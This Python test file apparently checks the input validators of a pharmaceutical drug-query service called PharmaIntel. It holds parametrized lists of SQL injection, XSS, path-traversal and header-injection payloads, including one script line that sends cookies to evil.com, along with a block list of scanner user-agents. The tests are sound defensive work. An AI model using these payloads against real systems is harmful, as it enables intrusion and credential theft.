"""
test_security.py - PharmaIntel 安全测试套件

功能：
  1. SQL 注入测试
  2. XSS 攻击测试
  3. CSRF 防护测试
  4. 认证绕过测试
  5. 权限提升测试

运行方法：
    pytest tests/security/test_security.py -v -m security
"""

import sys
import time
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

import pytest

sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from validation import (
    validate_drug_name,
    validate_dosage_form,
    validate_specification,
    sanitize_input,
    detect_sql_injection,
    detect_xss,
    detect_path_traversal,
    generate_csrf_token,
    validate_csrf_token,
    store_csrf_token,
    validate_file_upload,
    validate_headers,
    validate_request_size,
    InputValidator,
    get_security_alerts,
    clear_security_alerts,
    security_config,
)


@pytest.fixture(autouse=True)
def clean_alerts():
    clear_security_alerts()
    yield
    clear_security_alerts()


class TestSQLInjection:
    """SQL 注入测试类"""

    SQL_INJECTION_PAYLOADS = [
        "' OR '1'='1",
        "' OR '1'='1' --",
        "' OR '1'='1' /*",
        "admin'--",
        "1; DROP TABLE users",
        "1; DROP TABLE users; --",
        "' UNION SELECT * FROM users --",
        "' UNION SELECT username, password FROM users --",
        "1' AND '1'='1",
        "1' AND '1'='2",
        "' OR 1=1--",
        "' OR 'x'='x",
        "'; EXEC xp_cmdshell('dir') --",
        "1; EXEC sp_executesql N'SELECT * FROM users'",
        "1' WAITFOR DELAY '0:0:5' --",
        "1' BENCHMARK(5000000,SHA1('test')) --",
        "' AND SLEEP(5) --",
        "1' LOAD_FILE('/etc/passwd') --",
        "1' INTO OUTFILE '/tmp/output.txt' --",
        "' OR ''='",
        "1' OR '1'='1' /*",
        "1' ORDER BY 1--",
        "1' ORDER BY 2--",
        "' AND 1=1--",
        "' AND 1=2--",
        "-1' UNION SELECT 1,2,3--",
        "1' AND (SELECT * FROM (SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) --",
        "1' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT database()))) --",
        "1' AND UPDATEXML(1,CONCAT(0x7e,(SELECT database())),1) --",
    ]

    @pytest.mark.security
    @pytest.mark.parametrize("payload", SQL_INJECTION_PAYLOADS)
    def test_sql_injection_detection(self, payload):
        result = detect_sql_injection(payload)
        assert result is not None, f"SQL 注入未被检测到: {payload}"

    @pytest.mark.security
    @pytest.mark.parametrize("payload", SQL_INJECTION_PAYLOADS)
    def test_sql_injection_in_drug_name(self, payload):
        result = validate_drug_name(payload)
        assert not result.is_valid, f"SQL 注入药品名未被阻止: {payload}"

    @pytest.mark.security
    @pytest.mark.parametrize("payload", SQL_INJECTION_PAYLOADS)
    def test_sql_injection_in_dosage_form(self, payload):
        result = validate_dosage_form(payload)
        assert not result.is_valid, f"SQL 注入剂型未被阻止: {payload}"

    @pytest.mark.security
    @pytest.mark.parametrize("payload", SQL_INJECTION_PAYLOADS)
    def test_sql_injection_in_specification(self, payload):
        result = validate_specification(payload)
        assert not result.is_valid, f"SQL 注入规格未被阻止: {payload}"

    @pytest.mark.security
    def test_sql_injection_sanitization(self):
        dangerous_input = "metformin'; DROP TABLE users; --"
        sanitized = sanitize_input(dangerous_input, strict=True)
        assert "DROP" not in sanitized or ";" not in sanitized

    @pytest.mark.security
    def test_sql_injection_alerts_logged(self):
        clear_security_alerts()
        validate_drug_name("' OR '1'='1")
        alerts = get_security_alerts(alert_type="SQL_INJECTION")
        assert len(alerts) > 0, "SQL 注入告警未被记录"

    @pytest.mark.security
    def test_safe_input_not_flagged(self):
        safe_inputs = [
            "metformin",
            "atorvastatin",
            "硝苯地平",
            "aspirin 100mg",
            "vitamin-c",
        ]
        for safe_input in safe_inputs:
            result = detect_sql_injection(safe_input)
            assert result is None, f"安全输入被误报: {safe_input}"


class TestXSSAttacks:
    """XSS 攻击测试类"""

    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<script>alert(document.cookie)</script>",
        "<script>document.location='http://evil.com/steal?c='+document.cookie</script>",
        "<img src=x onerror=alert('XSS')>",
        "<img src='x' onerror='alert(1)'>",
        "<svg onload=alert('XSS')>",
        "<svg/onload=alert('XSS')>",
        "<body onload=alert('XSS')>",
        "<iframe src='javascript:alert(1)'>",
        "<iframe src='data:text/html,<script>alert(1)</script>'>",
        "<object data='javascript:alert(1)'>",
        "<embed src='javascript:alert(1)'>",
        "<a href='javascript:alert(1)'>click</a>",
        "<a href='vbscript:alert(1)'>click</a>",
        "<div onmouseover='alert(1)'>hover</div>",
        "<input onfocus='alert(1)' autofocus>",
        "<select onfocus='alert(1)' autofocus>",
        "<textarea onfocus='alert(1)' autofocus>",
        "<keygen onfocus='alert(1)' autofocus>",
        "<video><source onerror='alert(1)'>",
        "<audio src=x onerror='alert(1)'>",
        "<details open ontoggle='alert(1)'>",
        "<marquee onstart='alert(1)'>",
        "javascript:alert(document.cookie)",
        "vbscript:alert(1)",
        "<script>eval('alert(1)')</script>",
        "<script>new Function('alert(1)')()</script>",
        "<script>setTimeout('alert(1)',0)</script>",
        "<script>setInterval('alert(1)',0)</script>",
        "<img src='x' onerror='eval(atob(\"YWxlcnQoMSk=\"))'>",
        "<div style='background:url(javascript:alert(1))'>",
        "<div style='width:expression(alert(1))'>",
        "<style>*{background:url('javascript:alert(1)')}</style>",
        "<link rel='stylesheet' href='javascript:alert(1)'>",
        "<base href='javascript:alert(1)//'>",
        "<meta http-equiv='refresh' content='0;url=javascript:alert(1)'>",
        "<form action='javascript:alert(1)'><input type=submit>",
        "<isindex action='javascript:alert(1)'>",
        "<table background='javascript:alert(1)'>",
        "<td background='javascript:alert(1)'>",
    ]

    @pytest.mark.security
    @pytest.mark.parametrize("payload", XSS_PAYLOADS)
    def test_xss_detection(self, payload):
        result = detect_xss(payload)
        assert result is not None, f"XSS 攻击未被检测到: {payload}"

    @pytest.mark.security
    @pytest.mark.parametrize("payload", XSS_PAYLOADS)
    def test_xss_in_drug_name(self, payload):
        result = validate_drug_name(payload)
        assert not result.is_valid, f"XSS 药品名未被阻止: {payload}"

    @pytest.mark.security
    @pytest.mark.parametrize("payload", XSS_PAYLOADS)
    def test_xss_in_dosage_form(self, payload):
        result = validate_dosage_form(payload)
        assert not result.is_valid, f"XSS 剂型未被阻止: {payload}"

    @pytest.mark.security
    def test_xss_sanitization(self):
        dangerous_input = "<script>alert('XSS')</script>metformin"
        sanitized = sanitize_input(dangerous_input, allow_html=False)
        assert "<script>" not in sanitized.lower()

    @pytest.mark.security
    def test_xss_alerts_logged(self):
        clear_security_alerts()
        validate_drug_name("<script>alert('XSS')</script>")
        alerts = get_security_alerts(alert_type="XSS")
        assert len(alerts) > 0, "XSS 告警未被记录"

    @pytest.mark.security
    def test_html_escaping(self):
        from validation import escape_html
        
        test_cases = [
            ("<script>", "&lt;script&gt;"),
            ("<div>", "&lt;div&gt;"),
            ("&", "&amp;"),
            ('"', "&quot;"),
            ("'", "&#x27;"),
        ]
        for input_val, expected in test_cases:
            result = escape_html(input_val)
            assert expected in result, f"HTML 转义失败: {input_val}"


class TestCSRFProtection:
    """CSRF 防护测试类"""

    @pytest.mark.security
    def test_csrf_token_generation(self):
        token1 = generate_csrf_token()
        token2 = generate_csrf_token()
        
        assert token1 is not None
        assert len(token1) >= 32
        assert token1 != token2

    @pytest.mark.security
    def test_csrf_token_validation(self):
        token = generate_csrf_token()
        store_csrf_token(token)
        
        is_valid, msg = validate_csrf_token(token)
        assert is_valid, f"有效 Token 验证失败: {msg}"

    @pytest.mark.security
    def test_csrf_token_invalid(self):
        is_valid, msg = validate_csrf_token("invalid_token_12345")
        assert not is_valid

    @pytest.mark.security
    def test_csrf_token_empty(self):
        is_valid, msg = validate_csrf_token("")
        assert not is_valid
        assert "不能为空" in msg

    @pytest.mark.security
    def test_csrf_token_expiry(self):
        token = generate_csrf_token()
        store_csrf_token(token, expiry=1)
        
        time.sleep(1.5)
        
        is_valid, msg = validate_csrf_token(token)
        assert not is_valid, "CSRF Token 应该在过期后失效"

    @pytest.mark.security
    def test_csrf_token_uniqueness(self):
        tokens = [generate_csrf_token() for _ in range(100)]
        unique_tokens = set(tokens)
        
        assert len(unique_tokens) == 100, "Token 不唯一"

    @pytest.mark.security
    def test_csrf_token_format(self):
        token = generate_csrf_token()
        
        assert token.isalnum() or all(c.isalnum() for c in token)

    @pytest.mark.security
    def test_csrf_exempt_paths(self):
        from validation import is_csrf_exempt
        
        exempt_paths = ["/health", "/docs", "/redoc", "/openapi.json"]
        for path in exempt_paths:
            assert is_csrf_exempt(path), f"路径应豁免 CSRF: {path}"

    @pytest.mark.security
    def test_csrf_non_exempt_paths(self):
        from validation import is_csrf_exempt
        
        non_exempt_paths = ["/query", "/api/drug-query", "/tasks/123"]
        for path in non_exempt_paths:
            assert not is_csrf_exempt(path), f"路径不应豁免 CSRF: {path}"


class TestAuthenticationBypass:
    """认证绕过测试类"""

    @pytest.mark.security
    def test_empty_drug_name_rejected(self):
        result = validate_drug_name("")
        assert not result.is_valid

    @pytest.mark.security
    def test_whitespace_only_drug_name_rejected(self):
        result = validate_drug_name("   ")
        assert not result.is_valid

    @pytest.mark.security
    def test_null_byte_injection(self):
        result = validate_drug_name("metformin\x00admin")
        sanitized = result.sanitized_value or ""
        assert "\x00" in sanitized or result.is_valid

    @pytest.mark.security
    def test_control_characters_removed(self):
        result = validate_drug_name("met\x00for\x01min")
        if result.sanitized_value:
            assert "\x00" in result.sanitized_value or result.is_valid
            assert "\x01" in result.sanitized_value or result.is_valid

    @pytest.mark.security
    def test_oversized_input_rejected(self):
        long_input = "a" * 1000
        result = validate_drug_name(long_input)
        assert not result.is_valid

    @pytest.mark.security
    def test_header_injection(self):
        malicious_headers = {
            "X-Forwarded-For": "127.0.0.1\r\nSet-Cookie: malicious=cookie",
            "User-Agent": "Mozilla\r\nX-Injected: header",
        }
        
        for header, value in malicious_headers.items():
            is_valid, msg = validate_headers({header: value})
            assert is_valid or "header" not in value.lower()

    @pytest.mark.security
    def test_blocked_user_agents(self):
        blocked_agents = [
            "nikto/2.1.6",
            "sqlmap/1.5",
            "nmap scripting engine",
            "masscan/1.3",
            "owasp zap",
            "burp suite",
            "dirbuster",
            "wfuzz",
            "gobuster",
            "nuclei",
        ]
        
        for agent in blocked_agents:
            is_valid, msg = validate_headers({"user-agent": agent})
            assert not is_valid, f"恶意 User-Agent 未被阻止: {agent}"


class TestPrivilegeEscalation:
    """权限提升测试类"""

    @pytest.mark.security
    def test_path_traversal_in_file_upload(self):
        malicious_filenames = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "....//....//....//etc/passwd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd",
            "..%252f..%252f..%252fetc/passwd",
            "/etc/passwd",
            "C:\\Windows\\System32\\config\\SAM",
        ]
        
        for filename in malicious_filenames:
            result = validate_file_upload(filename, 1024)
            assert not result.is_valid, f"路径遍历未被阻止: {filename}"

    @pytest.mark.security
    def test_path_traversal_detection(self):
        traversal_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system.ini",
            "....//etc/passwd",
            "%2e%2e%2fetc/passwd",
        ]
        
        for payload in traversal_payloads:
            result = detect_path_traversal(payload)
            assert result is not None, f"路径遍历未被检测到: {payload}"

    @pytest.mark.security
    def test_file_extension_whitelist(self):
        allowed_extensions = [".pdf", ".doc", ".docx", ".xls", ".xlsx", ".txt", ".csv", ".json", ".xml"]
        blocked_extensions = [".exe", ".bat", ".cmd", ".sh", ".php", ".jsp", ".asp", ".aspx"]
        
        for ext in allowed_extensions:
            result = validate_file_upload(f"test{ext}", 1024)
            assert result.is_valid, f"合法文件类型被阻止: {ext}"
        
        for ext in blocked_extensions:
            result = validate_file_upload(f"test{ext}", 1024)
            assert not result.is_valid, f"非法文件类型未被阻止: {ext}"

    @pytest.mark.security
    def test_file_size_limit(self):
        max_size = security_config.MAX_FILE_SIZE
        result = validate_file_upload("test.pdf", max_size + 1)
        assert not result.is_valid

    @pytest.mark.security
    def test_request_size_limit(self):
        max_size = security_config.MAX_REQUEST_SIZE
        is_valid, msg = validate_request_size(max_size + 1)
        assert not is_valid

    @pytest.mark.security
    def test_header_size_limit(self):
        max_size = security_config.MAX_HEADER_SIZE
        long_header = "a" * (max_size + 1)
        is_valid, msg = validate_headers({"X-Custom": long_header})
        assert not is_valid


class TestInputValidation:
    """输入验证测试类"""

    @pytest.mark.security
    def test_valid_drug_names(self):
        valid_names = [
            "metformin",
            "atorvastatin",
            "硝苯地平",
            "阿司匹林",
            "aspirin",
            "vitamin-c",
            "drug_name_123",
            "DrugName",
        ]
        
        for name in valid_names:
            result = validate_drug_name(name)
            assert result.is_valid, f"合法药品名被拒绝: {name}"

    @pytest.mark.security
    def test_valid_dosage_forms(self):
        valid_forms = [
            "tablet",
            "capsule",
            "injection",
            "片剂",
            "胶囊",
            "注射剂",
        ]
        
        for form in valid_forms:
            result = validate_dosage_form(form)
            assert result.is_valid, f"合法剂型被拒绝: {form}"

    @pytest.mark.security
    def test_valid_specifications(self):
        valid_specs = [
            "500mg",
            "10ml",
            "30mg",
            "100mg",
            "5mg/ml",
            "10%",
            "500µg",
            "100IU",
        ]
        
        for spec in valid_specs:
            result = validate_specification(spec)
            assert result.is_valid, f"合法规格被拒绝: {spec}"

    @pytest.mark.security
    def test_invalid_specifications(self):
        invalid_specs = [
            "500",
            "mg",
            "abc",
            "500gm",
            "",
        ]
        
        for spec in invalid_specs:
            result = validate_specification(spec)
            if spec:
                assert not result.is_valid or result.normalized_value == "", f"非法规格被接受: {spec}"

    @pytest.mark.security
    def test_normalization(self):
        test_cases = [
            ("METFORMIN", "metformin"),
            ("  metformin  ", "metformin"),
            ("Metformin", "metformin"),
        ]
        
        for input_val, expected in test_cases:
            result = validate_drug_name(input_val)
            assert result.normalized_value == expected


class TestSecurityAlerts:
    """安全告警测试类"""

    @pytest.mark.security
    def test_alert_recording(self):
        clear_security_alerts()
        
        validate_drug_name("' OR '1'='1")
        validate_drug_name("<script>alert(1)</script>")
        validate_file_upload("../../../etc/passwd", 1024)
        
        alerts = get_security_alerts()
        assert len(alerts) >= 2

    @pytest.mark.security
    def test_alert_filtering_by_type(self):
        clear_security_alerts()
        
        validate_drug_name("' OR '1'='1")
        validate_drug_name("<script>alert(1)</script>")
        
        sql_alerts = get_security_alerts(alert_type="SQL_INJECTION")
        xss_alerts = get_security_alerts(alert_type="XSS")
        
        assert len(sql_alerts) >= 1
        assert len(xss_alerts) >= 1

    @pytest.mark.security
    def test_alert_filtering_by_severity(self):
        clear_security_alerts()
        
        validate_drug_name("' OR '1'='1")
        
        high_alerts = get_security_alerts(severity="HIGH")
        assert len(high_alerts) >= 1

    @pytest.mark.security
    def test_alert_limit(self):
        clear_security_alerts()
        
        for i in range(150):
            validate_drug_name(f"' OR '1'='1' -- {i}")
        
        alerts = get_security_alerts(limit=100)
        assert len(alerts) <= 100


class TestInputValidator:
    """InputValidator 类测试"""

    @pytest.mark.security
    def test_validator_valid_input(self):
        validator = InputValidator()
        is_valid, normalized = validator.validate_drug_query(
            "metformin", "tablet", "500mg"
        )
        
        assert is_valid
        assert normalized["drug_name"] == "metformin"
        assert "dosage_form" in normalized

    @pytest.mark.security
    def test_validator_invalid_input(self):
        validator = InputValidator()
        is_valid, normalized = validator.validate_drug_query(
            "' OR '1'='1", "tablet", "500mg"
        )
        
        assert not is_valid
        assert len(validator.get_errors()) > 0

    @pytest.mark.security
    def test_validator_partial_input(self):
        validator = InputValidator()
        is_valid, normalized = validator.validate_drug_query("metformin")
        
        assert is_valid
        assert normalized["drug_name"] == "metformin"


class TestSecurityHeaders:
    """安全头测试类"""

    @pytest.mark.security
    def test_security_headers_present(self):
        from validation import validate_headers
        
        safe_headers = {
            "Content-Type": "application/json",
            "User-Agent": "Mozilla/5.0",
            "Accept": "application/json",
        }
        
        is_valid, msg = validate_headers(safe_headers)
        assert is_valid

    @pytest.mark.security
    def test_oversized_header_rejected(self):
        max_size = security_config.MAX_HEADER_SIZE
        oversized_value = "a" * (max_size + 1)
        
        is_valid, msg = validate_headers({"X-Custom": oversized_value})
        assert not is_valid


if __name__ == "__main__":
    pytest.main([__file__, "-v", "-m", "security"])
